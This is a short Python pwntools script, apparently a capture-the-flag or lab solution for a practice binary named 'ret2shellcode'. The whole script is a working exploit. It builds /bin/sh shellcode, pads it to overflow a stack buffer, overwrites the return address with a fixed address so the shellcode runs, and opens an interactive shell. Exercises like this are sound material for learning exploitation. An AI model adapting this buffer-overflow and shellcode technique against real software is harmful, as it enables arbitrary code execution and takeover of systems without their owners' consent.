from pwn import *
context(arch='i386', os='linux')
context.log_level = 'debug'

p = process('./ret2shellcode')
sc = asm(shellcraft.sh())
p.sendline(sc.ljust(112, b'A') + p32(0x0804a080))
p.interactive()
